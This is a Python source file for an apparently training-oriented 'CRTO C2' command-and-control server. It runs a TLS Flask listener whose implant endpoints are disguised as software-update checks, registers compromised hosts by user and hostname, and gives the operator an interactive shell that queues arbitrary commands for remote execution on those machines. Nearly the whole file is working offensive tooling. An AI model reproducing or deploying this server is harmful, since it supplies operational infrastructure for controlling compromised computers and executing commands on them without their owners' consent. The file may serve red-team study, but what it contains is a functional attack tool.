import argparse
import base64
import json
import ssl
import os
import readline
import threading
import uuid
import logging
from queue import Queue, Empty
from threading import Thread, Lock
from datetime import datetime
from pathlib import Path

from flask import Flask, request, jsonify, abort

# --- 全局配置 ---
CERT_DIR = "certs"
CERT_PATH = os.path.join(CERT_DIR, "cert.pem")
KEY_PATH = os.path.join(CERT_DIR, "key.pem")

# 禁用 Flask 的標準日誌
log = logging.getLogger('werkzeug')
log.setLevel(logging.ERROR)

# --- 證書生成 ---
def generate_self_signed_cert(cert_path, key_path):
    """
    生成自簽名 TLS 憑證與私鑰，存於指定路徑。
    依賴 cryptography。如未安裝，將提示用戶安裝。
    """
    try:
        from cryptography import x509
        from cryptography.x509.oid import NameOID
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import rsa
        from cryptography.hazmat.backends import default_backend
        from datetime import timedelta
    except ImportError:
        print("[!] 缺少 cryptography，相容自動憑證生成。請先安裝: pip install cryptography")
        raise

    # 產生私鑰
    key = rsa.generate_private_key(
        public_exponent=65537,
        key_size=2048,
        backend=default_backend()
    )

    subject = issuer = x509.Name([
        x509.NameAttribute(NameOID.COUNTRY_NAME, u"US"),
        x509.NameAttribute(NameOID.STATE_OR_PROVINCE_NAME, u"CA"),
        x509.NameAttribute(NameOID.LOCALITY_NAME, u"Local"),
        x509.NameAttribute(NameOID.ORGANIZATION_NAME, u"CRTO C2"),
        x509.NameAttribute(NameOID.COMMON_NAME, u"localhost"),
    ])

    cert = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(issuer)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(datetime.utcnow())
        .not_valid_after(datetime.utcnow() + timedelta(days=365))
        .add_extension(
            x509.SubjectAlternativeName([x509.DNSName(u"localhost")]),
            critical=False,
        )
        .sign(key, hashes.SHA256(), default_backend())
    )

    # 寫入磁碟
    with open(key_path, "wb") as f:
        f.write(
            key.private_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PrivateFormat.TraditionalOpenSSL,
                encryption_algorithm=serialization.NoEncryption(),
            )
        )
    with open(cert_path, "wb") as f:
        f.write(cert.public_bytes(serialization.Encoding.PEM))

    print(f"[+] 已生成自簽名憑證: {cert_path}")
    print(f"[+] 已生成私鑰: {key_path}")


def ensure_certs_exist(cert_path, key_path):
    """
    確保憑證與私鑰存在；若不存在則自動生成。
    """
    cert_dir = os.path.dirname(cert_path)
    if cert_dir and not os.path.exists(cert_dir):
        os.makedirs(cert_dir, exist_ok=True)
        print(f"[*] 已建立憑證目錄: {cert_dir}")

    if not (os.path.exists(cert_path) and os.path.exists(key_path)):
        print("[!] 未找到 TLS 憑證，正在自動生成...")
        generate_self_signed_cert(cert_path, key_path)
    else:
        print("[+] TLS 憑證已存在。")

# --- C2 核心類 ---
class C2Session:
    def __init__(self, session_id, addr):
        self.id = session_id
        self.addr = addr
        self.metadata = {}
        self.task_queue = Queue()
        self.last_seen = datetime.utcnow()

    def enqueue_task(self, task):
        self.task_queue.put(task)

    def get_next_task(self):
        if not self.task_queue.empty():
            return self.task_queue.get()
        return {"command": "sleep", "interval": self.metadata.get('interval', 10)}

    def seen(self):
        self.last_seen = datetime.utcnow()

    def update_metadata(self, metadata):
        self.metadata.update(metadata)

class C2Server:
    def __init__(self):
        self.sessions = {}
        self.lock = Lock()
        self.response_queue = Queue()
        self.download_map = {}

    def handle_new_session(self, remote_addr, metadata):
        with self.lock:
            session_id = str(len(self.sessions) + 1)
            session = C2Session(session_id, (remote_addr, 0))
            session.update_metadata(metadata)
            self.sessions[session_id] = session
            print(f"\n[+] New Implant Registered: {metadata.get('user')}@{metadata.get('hostname')} from {remote_addr} (Session ID: {session_id})")
            return session_id

    def get_task_for_session(self, session_id):
        with self.lock:
            session = self.sessions.get(session_id)
            if not session: return None
            session.seen()
            task = session.get_next_task()
            task['task_id'] = str(uuid.uuid4())
            if task.get("command") == "download":
                self.download_map[task['task_id']] = task.get("local_path")
            return task

    def handle_task_result(self, session_id, task_id, output):
        with self.lock:
            if session_id not in self.sessions: return
        response = {"session_id": session_id, "task_id": task_id, "output": output, "status": "success"}
        self.response_queue.put(response)

    def process_responses(self):
        while True:
            try:
                response = self.response_queue.get(timeout=1)
                session_id = response.get('session_id')
                task_id = response.get('task_id')
                output = response.get('output')
                status = response.get('status')
                
                print(f"\n[+] Session {session_id} - Task {task_id} - Status: {status}")
                print(f"Output:\n{output}")
                print("-" * 50)
                
            except Empty:
                continue

class InteractiveC2Shell:
    def __init__(self, server: C2Server):
        self.c2_server = server
        self.active_session_id = None

    def interactive_shell(self):
        print("\nWelcome to the CRTO C2. Type 'help' for commands.")
        while True:
            try:
                prompt = "C2 > "
                if self.active_session_id:
                    prompt = f"C2 Session {self.active_session_id} > "
                
                cmd = input(prompt).strip()
                if not cmd:
                    continue
                
                parts = cmd.split()
                command = parts[0].lower()
                
                if command == 'exit':
                    break
                elif command == 'help':
                    self.show_help()
                elif command == 'sessions':
                    self.list_sessions()
                elif command == 'use' and len(parts) > 1:
                    self.use_session(parts[1])
                elif command == 'whoami' and self.active_session_id:
                    self.execute_command('whoami')
                elif command == 'pwd' and self.active_session_id:
                    self.execute_command('pwd')
                elif command == 'ls' and self.active_session_id:
                    self.execute_command('dir' if os.name == 'nt' else 'ls')
                elif command == 'execute' and len(parts) > 1 and self.active_session_id:
                    self.execute_command(' '.join(parts[1:]))
                else:
                    print(f"[-] Unknown command: {command}. Type 'help' for available commands.")
                
            except KeyboardInterrupt:
                print("\nType 'exit' to quit.")
                continue
            except Exception as e:
                print(f"[-] Error in shell: {e}")

    def show_help(self):
        print("""
Available Commands:
  help                    - Show this help message
  sessions               - List all active sessions
  use <session_id>       - Switch to a specific session
  whoami                 - Get current user (requires active session)
  pwd                    - Get current directory (requires active session)
  ls                     - List directory contents (requires active session)
  execute <command>      - Execute a command on active session
  exit                   - Exit the C2
        """)

    def list_sessions(self):
        with self.c2_server.lock:
            if not self.c2_server.sessions:
                print("[-] No active sessions")
                return
            
            print(f"\n{'ID':<4} {'User@Host':<25} {'Address':<15} {'Last Seen':<20}")
            print("-" * 70)
            for session_id, session in self.c2_server.sessions.items():
                user_host = f"{session.metadata.get('user', 'unknown')}@{session.metadata.get('hostname', 'unknown')}"
                addr = session.addr[0] if session.addr else 'unknown'
                last_seen = session.last_seen.strftime('%Y-%m-%d %H:%M:%S')
                print(f"{session_id:<4} {user_host:<25} {addr:<15} {last_seen:<20}")

    def use_session(self, session_id):
        with self.c2_server.lock:
            if session_id not in self.c2_server.sessions:
                print(f"[-] Session {session_id} not found")
                return
        
        self.active_session_id = session_id
        session = self.c2_server.sessions[session_id]
        user_host = f"{session.metadata.get('user', 'unknown')}@{session.metadata.get('hostname', 'unknown')}"
        print(f"[+] Switched to session {session_id} ({user_host})")

    def execute_command(self, command):
        if not self.active_session_id:
            print("[-] No active session. Use 'use <session_id>' first.")
            return
        
        session = self.c2_server.sessions.get(self.active_session_id)
        if not session:
            print("[-] Active session not found")
            return
        
        task = {
            "command": "execute",
            "args": [command],
            "task_id": str(uuid.uuid4())
        }
        session.enqueue_task(task)
        print(f"[+] Command '{command}' queued for session {self.active_session_id}")

    # ... (handle_upload, handle_download, etc. methods)

# --- Flask App 和路由 ---
c2_server = C2Server()
app = Flask(__name__)

@app.route('/api/v1/register', methods=['POST'])
def register():
    data = request.json
    metadata = data.get("metadata")
    if not metadata: abort(400)
    session_id = c2_server.handle_new_session(request.remote_addr, metadata)
    return jsonify({"session_id": session_id})

@app.route('/api/v1/updates/check', methods=['GET'])
def get_task():
    session_id = request.args.get('session_id')
    if not session_id:
        return jsonify({"error": "Missing session_id"}), 400
    
    task = c2_server.get_task_for_session(session_id)
    if not task:
        return jsonify({"error": "Session not found"}), 404
    
    return jsonify(task)

@app.route('/api/v1/updates/submit', methods=['POST'])
def submit_result():
    data = request.json
    session_id = data.get('session_id')
    task_id = data.get('task_id')
    output = data.get('output')
    
    if not all([session_id, task_id, output is not None]):
        return jsonify({"error": "Missing required fields"}), 400
    
    c2_server.handle_task_result(session_id, task_id, output)
    return jsonify({"status": "success"})

# --- 主執行邏輯 ---
def run_flask_app(host, port, use_tls):
    if use_tls:
        ensure_certs_exist(CERT_PATH, KEY_PATH)
        context = (CERT_PATH, KEY_PATH)
        app.run(host=host, port=port, ssl_context=context)
    else:
        app.run(host=host, port=port)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Advanced HTTP/S C2 Listener")
    parser.add_argument("--lhost", default="0.0.0.0", help="Host to listen on.")
    parser.add_argument("--lport", type=int, default=443, help="Port to listen on.")
    parser.add_argument("--no-tls", action="store_true", help="Disable TLS and run on HTTP.")
    args = parser.parse_args()

    response_thread = Thread(target=c2_server.process_responses, daemon=True)
    response_thread.start()

    shell = InteractiveC2Shell(c2_server)
    shell_thread = Thread(target=shell.interactive_shell, daemon=True)
    shell_thread.start()

    print(f"[*] Starting C2 server on {'https' if not args.no_tls else 'http'}://{args.lhost}:{args.lport}")
    run_flask_app(args.lhost, args.lport, not args.no_tls)
